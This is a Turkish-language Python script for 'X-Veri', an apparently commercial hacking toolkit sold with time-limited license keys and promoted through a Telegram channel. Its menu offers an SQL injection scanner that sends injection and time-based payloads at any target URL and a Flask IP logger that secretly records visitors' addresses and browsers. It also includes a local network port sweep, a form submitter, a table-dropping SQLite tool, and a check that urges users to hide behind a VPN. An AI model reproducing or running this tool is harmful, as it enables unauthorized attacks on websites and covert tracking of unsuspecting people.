#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import os, sys, json, time, random, string, socket, sqlite3, datetime, subprocess, threading
from urllib.parse import urlparse, parse_qs, urlencode, urljoin
from collections import deque

try:
    import requests
    from colorama import init, Fore, Style
    from flask import Flask, request, render_template_string
    from bs4 import BeautifulSoup
except ImportError as e:
    print(f"\n[!] Eksik modül: {e}")
    sys.exit(1)

init(autoreset=True)
R, G, Y, B, C, M, W = Fore.RED, Fore.GREEN, Fore.YELLOW, Fore.BLUE, Fore.CYAN, Fore.MAGENTA, Fore.WHITE
BR, DM, RS = Style.BRIGHT, Style.DIM, Style.RESET_ALL
SPONSOR_KANAL = "https://t.me/darkkanal7"
SPONSOR_ADMIN = "@zarkaCPT"

_KEY_DOSYA = os.path.join(os.path.dirname(os.path.abspath(__file__)), "keys.json")
_ADMIN_KEY = 'admin"or"9'
_KEYS = {}
_BASLANGIC = 0.0
_AKTIF_KEY = None
_KALAN = 0.0
_LISANS_AKTIF = False

def _keys_yukle():
    try:
        url = "https://raw.githubusercontent.com/knk27779-arch/X-Veri/main/keys.json"
        r = requests.get(url, timeout=5)
        if r.status_code == 200:
            d = r.json()
            with open(_KEY_DOSYA, "w", encoding="utf-8") as f:
                json.dump(d, f, ensure_ascii=False, indent=2)
            return d
    except Exception:
        pass
    if os.path.exists(_KEY_DOSYA):
        try:
            with open(_KEY_DOSYA, "r", encoding="utf-8") as f: return json.load(f)
        except Exception: return {}
    return {}

def _keys_kaydet(d):
    try:
        with open(_KEY_DOSYA, "w", encoding="utf-8") as f:
            json.dump(d, f, ensure_ascii=False, indent=2)
    except Exception: pass

def _sure_format(sn):
    sn = int(max(0, sn))
    s = sn % 60; d = (sn // 60) % 60; sa = (sn // 3600) % 24; g = sn // 86400
    if g: return f"{g}g {sa:02d}:{d:02d}:{s:02d}"
    if sa: return f"{sa:02d}:{d:02d}:{s:02d}"
    return f"{d:02d}:{s:02d}"

def _key_uret(sure_sn, tip_adi):
    global _KEYS
    parcalar = [''.join(random.choices(string.ascii_uppercase + string.digits, k=4)) for _ in range(3)]
    yeni = f"XV-{parcalar[0]}-{parcalar[1]}-{parcalar[2]}"
    _KEYS[yeni] = {"sure": sure_sn, "tip": tip_adi}
    _keys_kaydet(_KEYS)
    return yeni

def _sayac_kontrol():
    global _KALAN
    while True:
        if _LISANS_AKTIF and _AKTIF_KEY and _AKTIF_KEY in _KEYS:
            _KALAN = _BASLANGIC + _KEYS[_AKTIF_KEY]["sure"] - time.time()
            if _KALAN <= 0:
                print("\n" + R + BR + "[!] LİSANS SÜRESİ DOLDU! Kapatılıyor..." + RS)
                os._exit(1)
        time.sleep(1)

def temizle():
    os.system("cls" if os.name == "nt" else "clear")

def _admin_menu():
    global _KEYS
    while True:
        temizle()
        print(M + BR + "╔══ X-VERI ADMIN KEY ÜRETİCİ ══╗" + RS)
        print(G + BR + "  [1] " + W + "10 DK Key Üret")
        print(G + BR + "  [2] " + W + "1 Günlük Key Üret")
        print(G + BR + "  [3] " + W + "1 Aylık Key Üret")
        print(G + BR + "  [4] " + W + "Özel Süreli Key Üret")
        print(G + BR + "  [5] " + W + "Keyleri Listele")
        print(G + BR + "  [6] " + W + "Key Sil")
        print(R + BR + "  [0] " + W + "Araçlara Geç")
        sec = input(Y + BR + "\n  Seçim > " + W).strip()
        if sec == "1":
            k = _key_uret(600, "10 DK")
            print("\n" + G + BR + "[✓] Key: " + Y + BR + k); input(C + BR + "Enter...")
        elif sec == "2":
            k = _key_uret(86400, "1 GÜN")
            print("\n" + G + BR + "[✓] Key: " + Y + BR + k); input(C + BR + "Enter...")
        elif sec == "3":
            k = _key_uret(2592000, "1 AY")
            print("\n" + G + BR + "[✓] Key: " + Y + BR + k); input(C + BR + "Enter...")
        elif sec == "4":
            try:
                dk = int(input(Y + BR + "  Kaç dakika? > " + W).strip())
                if dk <= 0: raise ValueError
                tip = f"{dk} DK" if dk < 60 else (f"{dk//60} SAAT" if dk < 1440 else f"{dk//1440} GÜN")
                k = _key_uret(dk * 60, tip)
                print("\n" + G + BR + "[✓] Key: " + Y + BR + k)
            except Exception: print(R + BR + "[!] Geçersiz.")
            input(C + BR + "Enter...")
        elif sec == "5":
            print("\n" + C + BR + "  Kayıtlı Keyler:")
            if not _KEYS: print(R + "  (boş)")
            for k, v in _KEYS.items(): print(f"  {Y}{k}  {G}{v['tip']}{RS}")
            input("\n" + C + BR + "Enter...")
        elif sec == "6":
            k = input(Y + BR + "  Silinecek key > " + W).strip()
            if k in _KEYS: del _KEYS[k]; _keys_kaydet(_KEYS); print(G + BR + "[✓] Silindi.")
            else: print(R + BR + "[!] Bulunamadı.")
            input(C + BR + "Enter...")
        elif sec == "0": return
        else: time.sleep(1)

def _key_dogrula():
    global _BASLANGIC, _AKTIF_KEY, _KALAN, _LISANS_AKTIF, _KEYS
    _KEYS = _keys_yukle()
    temizle()
    print(M + BR + "╔══ X-VERI LİSANS DOĞRULAMA ══╗" + RS)
    print(C + BR + " Lütfen geçerli bir lisans anahtarı girin." + RS)
    deneme = 3
    while deneme > 0:
        try: key = input(G + BR + " KEY > " + W).strip()
        except (EOFError, KeyboardInterrupt): sys.exit(0)
        if key == _ADMIN_KEY:
            _AKTIF_KEY = "__ADMIN__"
            print("\n" + G + BR + "[✓] ADMIN girişi başarılı!" + RS)
            time.sleep(1); _admin_menu(); _AKTIF_KEY = None; _LISANS_AKTIF = True
            return True
        if key in _KEYS:
            _AKTIF_KEY = key; _BASLANGIC = time.time(); _KALAN = _KEYS[key]["sure"]; _LISANS_AKTIF = True
            print("\n" + G + BR + "[✓] Lisans onaylandı!" + RS)
            print(C + BR + "[✓] Süre: " + W + _KEYS[key]["tip"])
            time.sleep(1.5)
            threading.Thread(target=_sayac_kontrol, daemon=True).start()
            return True
        deneme -= 1
        print(R + BR + f"[!] Geçersiz anahtar! Kalan hak: {deneme}")
    sys.exit(1)

LOGO = r"""
██╗  ██╗   ██╗   ██╗███████╗██████╗ ██╗
╚██╗██╔╝   ╚██╗ ██╔╝██╔════╝██╔══██╗██║
 ╚███╔╝     ╚████╔╝ █████╗  ██████╔╝██║
 ██╔██╗      ╚██╔╝  ██╔══╝  ██╔══██╗██║
██╔╝ ██╗      ██║   ███████╗██║  ██║██║
╚═╝  ╚═╝      ╚═╝   ╚══════╝╚═╝  ╚═╝╚═╝
"""

def buyuk_logo():
    colors = [R, Y, G, C, B, M]
    for i, line in enumerate(LOGO.strip("\n").split("\n")):
        print(colors[i % len(colors)] + BR + line)
    print()

def reklam_goster():
    print(M + BR + "╔══ SPONSOR ══╗")
    print(M + BR + "║ " + Y + BR + f"{SPONSOR_KANAL:<33}" + M + BR + "║")
    print(M + BR + "║ " + Y + BR + f"{SPONSOR_ADMIN:<33}" + M + BR + "║")
    print(M + BR + "╚══════════════╝")

def reklam_kisa():
    print(M + BR + "[📢] Sponsor: " + C + BR + SPONSOR_KANAL + M + BR + " | " + C + BR + SPONSOR_ADMIN)

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Version/17.1 Safari/605.1.15",
    "Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 Chrome/120.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148",
]

def ua_headers(ua_mode="random"):
    ua = random.choice(USER_AGENTS) if ua_mode == "random" else ua_mode
    return {"User-Agent": ua, "Accept": "*/*", "Accept-Language": "tr-TR,tr;q=0.9,en;q=0.8"}

def ua_sec():
    print(C + BR + "\n╔══ USER-AGENT SEÇ ══╗")
    print(G + BR + "  [0] " + W + "Rastgele")
    for i, ua in enumerate(USER_AGENTS, 1): print(Y + BR + f"  [{i}] " + W + ua[:60])
    sec = input(Y + BR + "\n  Seçim > " + W).strip()
    if sec == "0" or sec == "": return "random"
    try:
        idx = int(sec) - 1
        if 0 <= idx < len(USER_AGENTS): return USER_AGENTS[idx]
    except ValueError: pass
    return "random"

def vpn_kontrol():
    print(M + BR + "[*] VPN kontrol ediliyor...")
    try:
        r = requests.get("http://ip-api.com/json/?fields=status,country,isp,proxy,hosting,query", timeout=6)
        data = r.json()
        print(C + BR + "[*] IP: " + W + str(data.get("query")))
        if not (data.get("proxy") or data.get("hosting")):
            print(R + BR + "[!] UYARI: VPN/Proxy tespit edilmedi! VPN açmanız önerilir. Yine de devam ediliyor..."); time.sleep(2)
        print(G + BR + "[✓] VPN/Proxy tespit edildi.\n")
    except requests.RequestException as e:
        print(R + BR + f"[!] UYARI: Bağlantı hatası: {e}. Devam ediliyor..."); time.sleep(2)

PAYLOADS = ["'", "\"", "' OR '1'='1", "' OR '1'='1' --", "1' AND SLEEP(5)--", "' UNION SELECT NULL--", "' OR 1=1--", "admin'--"]
ERRORS = ["you have an error in your sql syntax", "unclosed quotation mark", "sqlstate", "mysql_fetch", "ora-01756", "quoted string not properly terminated", "warning: mysql", "syntax error", "sql syntax", "division by zero"]

def sqli_tara(url, ua_mode="random"):
    print(Y + BR + "[*] Taranıyor: " + W + url)
    parsed = urlparse(url); params = parse_qs(parsed.query)
    if not params: print(R + BR + "[!] URL'de parametre yok."); return
    print(C + BR + "[*] Parametreler: " + W + ", ".join(params.keys()))
    for param in params:
        for idx, payload in enumerate(PAYLOADS, 1):
            test_params = {k: v[0] for k, v in params.items()}; test_params[param] = payload
            test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urlencode(test_params)}"
            print(DM + f"  [{idx}/{len(PAYLOADS)}] {param}={payload!r}")
            try:
                start = time.time()
                r = requests.get(test_url, timeout=8, headers=ua_headers(ua_mode))
                elapsed = time.time() - start; body_low = r.text.lower()
                for err in ERRORS:
                    if err in body_low:
                        print(G + BR + "\n[✓] SQL INJECTION TESPİT EDİLDİ!")
                        print(G + BR + "  Parametre : " + Y + param)
                        print(G + BR + "  Payload   : " + Y + repr(payload))
                        print(G + BR + "  Hata      : " + Y + err)
                        reklam_kisa(); return True
                if "SLEEP" in payload and elapsed >= 4:
                    print(G + BR + f"\n[✓] Time-based SQLi ({param}) - {elapsed:.2f}s")
                    reklam_kisa(); return True
            except requests.RequestException: continue
    print(R + BR + "\n[!] Açık bulunamadı."); return False

LOG_FILE = "xveri_visitors.log"
HTML_PAGE = """<!DOCTYPE html><html><head><title>X-Veri</title><meta charset="utf-8"></head>
<body style="background:#0a0a0a;color:#00ff88;font-family:monospace;text-align:center;padding-top:100px;">
<h1 style="color:#ff00ff;">X - V E R I</h1><p>Kayıt alındı.</p>
<hr style="width:300px;border-color:#00ff88;"></body></html>"""
app = Flask(__name__)

@app.route("/")
def index():
    ip = (request.headers.get("X-Forwarded-For", request.remote_addr) or "unknown").split(",")[0].strip()
    data = {"time": datetime.datetime.now().isoformat(), "ip": ip, "user_agent": request.headers.get("User-Agent")}
    with open(LOG_FILE, "a", encoding="utf-8") as f: f.write(json.dumps(data, ensure_ascii=False) + "\n")
    print(G + BR + "[+] Ziyaretçi: " + Y + ip + C + f" ({data['time']})")
    return render_template_string(HTML_PAGE)

def ip_logger_baslat():
    print(G + BR + "\n[*] IP Logger -> http://0.0.0.0:5000"); reklam_kisa()
    try: app.run(host="0.0.0.0", port=5000, debug=False, use_reloader=False)
    except KeyboardInterrupt: print(R + BR + "\n[!] Durduruldu.")

def scraper(url, ua_mode="random"):
    print(Y + BR + f"\n[*] Scraper: " + W + url)
    try:
        r = requests.get(url, headers=ua_headers(ua_mode), timeout=10)
        soup = BeautifulSoup(r.text, "html.parser")
        title = soup.title.string.strip() if soup.title and soup.title.string else "(yok)"
        print(G + BR + "[✓] Başlık: " + W + title)
        links = soup.find_all("a", href=True)
        print(C + BR + f"[*] Linkler: {len(links)}")
        for a in links[:15]:
            print(W + f"    {(a.get_text(strip=True)[:35] or '(boş)')} " + Y + "-> " + C + a["href"][:80])
    except Exception as e: print(R + BR + f"[!] Hata: {e}")
    reklam_kisa()

def scraper_kaydet(url, ua_mode="random"):
    fname = f"scrape_{datetime.datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
    try:
        r = requests.get(url, headers=ua_headers(ua_mode), timeout=10)
        soup = BeautifulSoup(r.text, "html.parser")
        with open(fname, "w", encoding="utf-8") as f:
            f.write(f"URL: {url}\nTarih: {datetime.datetime.now()}\n" + "=" * 60 + "\n")
            f.write(soup.get_text(separator="\n", strip=True))
        print(G + BR + "[✓] Kaydedildi: " + Y + fname)
    except Exception as e: print(R + BR + f"[!] Hata: {e}")
    reklam_kisa()

def crawler(start_url, max_pages=20, ua_mode="random", same_domain=True):
    print(Y + BR + f"\n[*] Crawler: " + W + start_url)
    base = urlparse(start_url).netloc; visited, queue, found = set(), deque([start_url]), []
    while queue and len(visited) < max_pages:
        url = queue.popleft()
        if url in visited: continue
        visited.add(url)
        try:
            r = requests.get(url, headers=ua_headers(ua_mode), timeout=8)
            if r.status_code != 200: continue
            print(G + BR + f"  [✓ {len(visited):03d}] " + W + url[:80]); found.append(url)
            soup = BeautifulSoup(r.text, "html.parser")
            for a in soup.find_all("a", href=True):
                link = urljoin(url, a["href"]).split("#")[0]
                if urlparse(link).scheme in ("http", "https") and (not same_domain or urlparse(link).netloc == base):
                    if link not in visited and link not in queue: queue.append(link)
            time.sleep(0.2)
        except Exception: continue
    print(G + BR + f"\n[✓] Crawler bitti. {len(found)} sayfa."); reklam_kisa()

def site_duzenle(url, ua_mode="random"):
    print(Y + BR + f"\n[*] Site Editör: " + W + url)
    try:
        r = requests.get(url, headers=ua_headers(ua_mode), timeout=10)
        soup = BeautifulSoup(r.text, "html.parser"); forms = soup.find_all("form")
        if not forms: print(R + BR + "[!] Form bulunamadı."); return
        for i, form in enumerate(forms):
            print(Y + BR + f"  [{i+1}] {form.get('method','GET').upper()} {urljoin(url, form.get('action', url))}")
        sec = int(input(Y + BR + "Form no > " + W).strip() or "1") - 1
        form = forms[sec]; action = urljoin(url, form.get("action", url)); method = (form.get("method") or "GET").upper(); data = {}
        for inp in form.find_all(["input", "textarea", "select"]):
            name = inp.get("name")
            if name:
                val = input(Y + BR + f"  {name} > " + W).strip()
                if val: data[name] = val
        resp = requests.post(action, data=data, headers=ua_headers(ua_mode), timeout=10) if method == "POST" else requests.get(action, params=data, headers=ua_headers(ua_mode), timeout=10)
        print(G + BR + f"[✓] HTTP {resp.status_code}")
    except Exception as e: print(R + BR + f"[!] Hata: {e}")
    reklam_kisa()

def yerel_db_wipe(db_path):
    print(Y + BR + f"\n[*] Yerel DB Test: " + W + db_path)
    if not os.path.exists(db_path): print(R + BR + "[!] Dosya bulunamadı."); return
    conn = None
    try:
        conn = sqlite3.connect(db_path); cur = conn.cursor()
        cur.execute("SELECT name FROM sqlite_master WHERE type='table';")
        tables = [row[0] for row in cur.fetchall()]
        if not tables: print(R + BR + "[!] Tablo yok."); return
        print(C + BR + "[*] Tablolar:")
        for i, t in enumerate(tables, 1):
            cur.execute(f"SELECT COUNT(*) FROM {t}"); print(W + f"    [{i}] {t} ({cur.fetchone()[0]} kayıt)")
        sec = input(Y + BR + "\n  Silinecek tablo no (boş=iptal) > " + W).strip()
        if not sec: return
        table = tables[int(sec) - 1]
        if input(R + BR + f"  '{table}' DROP edilsin mi? [e/H] > " + W).lower() == "e":
            cur.execute(f"DROP TABLE {table}"); conn.commit(); print(G + BR + f"[✓] {table} silindi."); reklam_kisa()
    except sqlite3.Error as e: print(R + BR + f"[!] SQLite hatası: {e}")
    finally:
        if conn: conn.close()

def wifi_audit():
    print(Y + BR + "\n[*] Wi-Fi Denetim (salt okunur)")
    try:
        out = subprocess.check_output(["termux-wifi-connectioninfo"], stderr=subprocess.DEVNULL, timeout=5).decode()
        info = json.loads(out); print(C + BR + "[*] Bağlı Ağ:")
        print(W + "    SSID: " + Y + str(info.get("ssid")))
        print(W + "    IP  : " + Y + str(info.get("ip")))
    except Exception: print(DM + "    (termux-api yok veya Wi-Fi bilgisi okunamadı)")
    try:
        local_ip = socket.gethostbyname(socket.gethostname()); base = local_ip.rsplit(".", 1)[0]
        print(C + BR + f"\n[*] Yerel Ağ Taraması ({base}.1-254)"); found = []
        for i in range(1, 255):
            ip = f"{base}.{i}"; s = socket.socket(socket.AF_INET, socket.SOCK_STREAM); s.settimeout(0.05)
            if s.connect_ex((ip, 80)) == 0 or s.connect_ex((ip, 5000)) == 0: found.append(ip); print(G + BR + f"    [✓] {ip} açık")
            s.close()
        print(C + BR + f"[*] Toplam bulunan: {len(found)}")
    except Exception as e: print(R + BR + f"[!] Tarama hatası: {e}")
    reklam_kisa()

def loglari_goster():
    if not os.path.exists(LOG_FILE): print(R + BR + "[!] Kayıt yok."); return
    count = 0
    with open(LOG_FILE, "r", encoding="utf-8") as f:
        for line in f:
            try:
                d = json.loads(line); count += 1; print(W + f"  [{count}] " + Y + d["time"] + C + f"  {d['ip']}")
            except Exception: continue
    print(G + BR + f"[✓] Toplam {count}")

def loglari_temizle():
    if os.path.exists(LOG_FILE): open(LOG_FILE, "w").close(); print(G + BR + "[✓] Temizlendi.")

def menu(ua_mode):
    temizle(); buyuk_logo()
    print(C + BR + "  ══════ " + Y + BR + "SQLi • IP Logger • Scraper • Crawler • Site Edit • DB • Wi-Fi" + C + BR + " ══════")
    if _AKTIF_KEY == "__ADMIN__": print(M + BR + "  [ADMIN MODU]")
    elif _AKTIF_KEY and _AKTIF_KEY in _KEYS:
        kalan_guncel = max(0, _BASLANGIC + _KEYS[_AKTIF_KEY]["sure"] - time.time())
        print(G + BR + "  [LİSANS] " + Y + BR + _KEYS[_AKTIF_KEY]["tip"] + " | " + M + BR + f"Kalan: {_sure_format(kalan_guncel)}")
    print(); reklam_goster()
    print(G + BR + "  [1] " + W + "SQL Injection Tara")
    print(G + BR + "  [2] " + W + "IP Logger Başlat")
    print(G + BR + "  [3] " + W + "Web Scraper")
    print(G + BR + "  [4] " + W + "Web Scraper + Kaydet")
    print(G + BR + "  [5] " + W + "Web Crawler")
    print(G + BR + "  [6] " + W + "SİTE DÜZENLE (Form POST)")
    print(G + BR + "  [7] " + W + "YEREL DB TEST (SQLite Wipe)")
    print(G + BR + "  [8] " + W + "Wi-Fi DENETİM")
    print(G + BR + "  [9] " + W + "Logları Görüntüle")
    print(G + BR + " [10] " + W + "Logları Temizle")
    print(G + BR + " [11] " + W + "User-Agent Değiştir")
    print(R + BR + "  [0] " + W + "Çıkış")
    return input(Y + BR + "\n  Seçim > " + W).strip()

def main():
    temizle(); buyuk_logo(); reklam_goster(); # vpn_kontrol()
    ua_mode = "random"
    while True:
        secim = menu(ua_mode)
        if secim == "1":
            url = input(Y + BR + "Hedef URL > " + W).strip()
            if url: sqli_tara(url, ua_mode)
            input(C + BR + "Enter...")
        elif secim == "2": ip_logger_baslat()
        elif secim == "3":
            url = input(Y + BR + "URL > " + W).strip()
            if url: scraper(url, ua_mode)
            input(C + BR + "Enter...")
        elif secim == "4":
            url = input(Y + BR + "URL > " + W).strip()
            if url: scraper_kaydet(url, ua_mode)
            input(C + BR + "Enter...")
        elif secim == "5":
            url = input(Y + BR + "URL > " + W).strip()
            try: maxp = int(input(Y + BR + "Max sayfa [20] > " + W) or "20")
            except ValueError: maxp = 20
            same = input(Y + BR + "Aynı domain? [E/h] > " + W).lower() != "h"
            if url: crawler(url, maxp, ua_mode, same)
            input(C + BR + "Enter...")
        elif secim == "6":
            url = input(Y + BR + "URL > " + W).strip()
            if url: site_duzenle(url, ua_mode)
            input(C + BR + "Enter...")
        elif secim == "7":
            db = input(Y + BR + "SQLite dosya yolu (örn: test.db) > " + W)
            if db: yerel_db_wipe(db)
            input(C + BR + "Enter...")
        elif secim == "8": wifi_audit(); input(C + BR + "Enter...")
        elif secim == "9": loglari_goster(); input(C + BR + "Enter...")
        elif secim == "10": loglari_temizle(); input(C + BR + "Enter...")
        elif secim == "11": ua_mode = ua_sec(); input(C + BR + "Enter...")
        elif secim == "0":
            print(R + BR + "Çıkılıyor..."); reklam_kisa(); sys.exit(0)
        else:
            print(R + BR + "Geçersiz."); time.sleep(1)

if __name__ == "__main__":
    try:
        if not _key_dogrula(): sys.exit(0)
        main()
    except KeyboardInterrupt:
        print(R + BR + "\nİptal edildi."); sys.exit(0)
